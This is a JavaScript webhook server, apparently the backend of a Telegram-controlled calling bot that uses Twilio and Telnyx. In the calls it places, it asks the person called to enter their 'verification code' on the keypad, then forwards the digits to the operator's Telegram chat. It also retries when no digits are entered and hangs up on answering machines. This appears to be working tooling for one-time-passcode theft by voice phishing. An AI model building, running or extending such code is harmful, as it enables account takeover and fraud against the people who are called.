const express = require('express');
const twilioService = require('./twilio-service');
const storage = require('./storage');
const { logger, maskPhone } = require('./logger');

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());

// Store reference to bot for sending messages
let botInstance = null;

function setBotInstance(bot) {
    botInstance = bot;
}

// Health check
app.get('/health', (req, res) => {
    res.json({ status: 'ok', timestamp: new Date().toISOString() });
});

// Handle DTMF digits received
app.post('/twilio/gather', async (req, res) => {
    const { callSid } = req.query;
    const digits = req.body.Digits;

    logger.info('Digits received', { callSid, digitCount: digits?.length });

    const callData = storage.getCall(callSid);
    if (callData && digits && botInstance) {
        try {
            const message = `✅ **Call to ${maskPhone(callData.phoneNumber)} completed.**\n\n` +
                `📞 Entered digits: \`${digits}\``;

            await botInstance.telegram.sendMessage(callData.chatId, message, { parse_mode: 'Markdown' });
            logger.info('Digits sent to user', { chatId: callData.chatId, callSid });
        } catch (err) {
            logger.error('Failed to send digits to user', { error: err.message, callSid });
        }
        storage.removeCall(callSid);
    }

    // Thank the caller and hang up
    const VoiceResponse = require('twilio').twiml.VoiceResponse;
    const response = new VoiceResponse();
    response.say({ voice: 'Polly.Matthew' }, 'Thank you. Goodbye.');
    response.hangup();

    res.type('text/xml');
    res.send(response.toString());
});

// Handle no input - retry once
app.post('/twilio/no-input', (req, res) => {
    const { callSid } = req.query;

    logger.info('No input received, retrying', { callSid });

    // Generate TwiML with retry flag
    const twiml = twilioService.generateTwiML(callSid, true);

    res.type('text/xml');
    res.send(twiml);
});

// Handle call status updates
app.post('/twilio/status', async (req, res) => {
    const { callSid } = req.query;
    const status = req.body.CallStatus;
    const duration = req.body.CallDuration;

    logger.info('Call status update', { callSid, status, duration });

    const callData = storage.getCall(callSid);

    if (!callData || !botInstance) {
        return res.sendStatus(200);
    }

    try {
        // Status-specific notifications
        switch (status) {
            case 'ringing':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `🔔 **Ringing...** ${maskPhone(callData.phoneNumber)}`,
                    { parse_mode: 'Markdown' }
                );
                break;

            case 'in-progress':
            case 'answered':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `✅ **Answered!** Waiting for digits...`,
                    { parse_mode: 'Markdown' }
                );
                break;

            case 'completed':
                // Only notify if we didn't already send digits (handled in /gather)
                // This is a fallback for when call completes without digit entry
                if (storage.getCall(callSid)) {
                    await botInstance.telegram.sendMessage(
                        callData.chatId,
                        `📞 Call to ${maskPhone(callData.phoneNumber)} ended (${duration || 0}s)`,
                        { parse_mode: 'Markdown' }
                    );
                    storage.removeCall(callSid);
                }
                break;

            case 'failed':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `❌ Call failed. Please check the phone number.`,
                    { parse_mode: 'Markdown' }
                );
                storage.removeCall(callSid);
                break;

            case 'busy':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `📵 Line busy. Try again later.`,
                    { parse_mode: 'Markdown' }
                );
                storage.removeCall(callSid);
                break;

            case 'no-answer':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `📞 No answer. Try again later.`,
                    { parse_mode: 'Markdown' }
                );
                storage.removeCall(callSid);
                break;

            case 'canceled':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `🚫 Call canceled.`,
                    { parse_mode: 'Markdown' }
                );
                storage.removeCall(callSid);
                break;
        }
    } catch (err) {
        logger.error('Failed to notify user of call status', { error: err.message, status });
    }

    res.sendStatus(200);
});

// ==================== TELNYX WEBHOOKS ====================

let telnyxService = null;
try {
    telnyxService = require('./telnyx-service');
} catch (e) {
    // Telnyx not configured
}

// Handle Telnyx call events
app.post('/telnyx/events', async (req, res) => {
    const { callId } = req.query;
    const event = req.body?.data;
    const eventType = event?.event_type;
    const callControlId = event?.payload?.call_control_id;

    logger.info('Telnyx event', { callId, eventType, callControlId });

    const callData = storage.getCall(callId);

    if (!callData || !botInstance) {
        return res.sendStatus(200);
    }

    try {
        switch (eventType) {
            case 'call.initiated':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `📞 **Calling...** ${maskPhone(callData.phoneNumber)}`,
                    { parse_mode: 'Markdown' }
                );
                break;

            case 'call.ringing':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `🔔 **Ringing...** ${maskPhone(callData.phoneNumber)}`,
                    { parse_mode: 'Markdown' }
                );
                break;

            case 'call.answered':
                await botInstance.telegram.sendMessage(
                    callData.chatId,
                    `✅ **Answered!** Waiting for digits...`,
                    { parse_mode: 'Markdown' }
                );
                // Start gathering digits
                if (telnyxService && callControlId) {
                    await telnyxService.gatherDigits(callControlId, callId);
                }
                break;

            case 'call.gather.ended':
                const digits = event?.payload?.digits;
                if (digits) {
                    await botInstance.telegram.sendMessage(
                        callData.chatId,
                        `✅ **Call to ${maskPhone(callData.phoneNumber)} completed.**\n\n` +
                        `📞 Entered digits: \`${digits}\``,
                        { parse_mode: 'Markdown' }
                    );
                    // Say thank you and hang up
                    if (telnyxService && callControlId) {
                        await telnyxService.speak(callControlId, 'Thank you. Goodbye.');
                        setTimeout(() => telnyxService.hangup(callControlId), 2000);
                    }
                    storage.removeCall(callId);
                } else {
                    // No digits - retry
                    const clientState = event?.payload?.client_state;
                    let isRetry = false;
                    try {
                        const state = JSON.parse(Buffer.from(clientState || '', 'base64').toString());
                        isRetry = state.retry;
                    } catch (e) { }

                    if (!isRetry && telnyxService && callControlId) {
                        await botInstance.telegram.sendMessage(
                            callData.chatId,
                            `⏳ No input. Retrying...`,
                            { parse_mode: 'Markdown' }
                        );
                        // Retry gather
                        await telnyxService.getClient().calls.gather_using_speak(callControlId, {
                            payload: "We didn't receive any input. Please enter your verification code followed by the pound key.",
                            voice: 'female',
                            language: 'en-US',
                            minimum_digits: 4,
                            maximum_digits: 8,
                            terminating_digit: '#',
                            timeout_millis: 15000,
                            client_state: Buffer.from(JSON.stringify({ callId, retry: true })).toString('base64')
                        });
                    } else {
                        // Already retried - hang up
                        await botInstance.telegram.sendMessage(
                            callData.chatId,
                            `📞 No input received. Call ended.`,
                            { parse_mode: 'Markdown' }
                        );
                        if (telnyxService && callControlId) {
                            await telnyxService.speak(callControlId, 'No input received. Goodbye.');
                            setTimeout(() => telnyxService.hangup(callControlId), 2000);
                        }
                        storage.removeCall(callId);
                    }
                }
                break;

            case 'call.hangup':
                if (storage.getCall(callId)) {
                    await botInstance.telegram.sendMessage(
                        callData.chatId,
                        `📞 Call ended.`,
                        { parse_mode: 'Markdown' }
                    );
                    storage.removeCall(callId);
                }
                break;

            case 'call.machine.detection.ended':
                // Answering machine detected
                const result = event?.payload?.result;
                if (result === 'machine') {
                    await botInstance.telegram.sendMessage(
                        callData.chatId,
                        `📠 Answering machine detected. Call ended.`,
                        { parse_mode: 'Markdown' }
                    );
                    if (telnyxService && callControlId) {
                        await telnyxService.hangup(callControlId);
                    }
                    storage.removeCall(callId);
                }
                break;
        }
    } catch (err) {
        logger.error('Failed to handle Telnyx event', { error: err.message, eventType });
    }

    res.sendStatus(200);
});

// Telnyx gather callback (for TeXML mode)
app.post('/telnyx/gather', async (req, res) => {
    const { callId } = req.query;
    const digits = req.body.Digits;

    logger.info('Telnyx digits received', { callId, digitCount: digits?.length });

    const callData = storage.getCall(callId);
    if (callData && digits && botInstance) {
        try {
            await botInstance.telegram.sendMessage(
                callData.chatId,
                `✅ **Call to ${maskPhone(callData.phoneNumber)} completed.**\n\n` +
                `📞 Entered digits: \`${digits}\``,
                { parse_mode: 'Markdown' }
            );
            storage.removeCall(callId);
        } catch (err) {
            logger.error('Failed to send Telnyx digits to user', { error: err.message });
        }
    }

    // TeXML response
    res.type('text/xml');
    res.send('<?xml version="1.0" encoding="UTF-8"?><Response><Say voice="alice">Thank you. Goodbye.</Say><Hangup/></Response>');
});

// Telnyx no-input callback
app.post('/telnyx/no-input', async (req, res) => {
    const { callId } = req.query;

    logger.info('Telnyx no input, retrying', { callId });

    const callData = storage.getCall(callId);
    if (callData && botInstance) {
        await botInstance.telegram.sendMessage(
            callData.chatId,
            `⏳ No input. Retrying...`,
            { parse_mode: 'Markdown' }
        );
    }

    // TeXML response with retry
    if (telnyxService) {
        res.type('text/xml');
        res.send(telnyxService.generateTeXML(callId, true));
    } else {
        res.sendStatus(200);
    }
});

function startServer(port = 3000) {
    return new Promise((resolve) => {
        const server = app.listen(port, () => {
            logger.info(`Webhook server listening on port ${port}`);
            resolve(server);
        });
    });
}

module.exports = { app, startServer, setBotInstance };
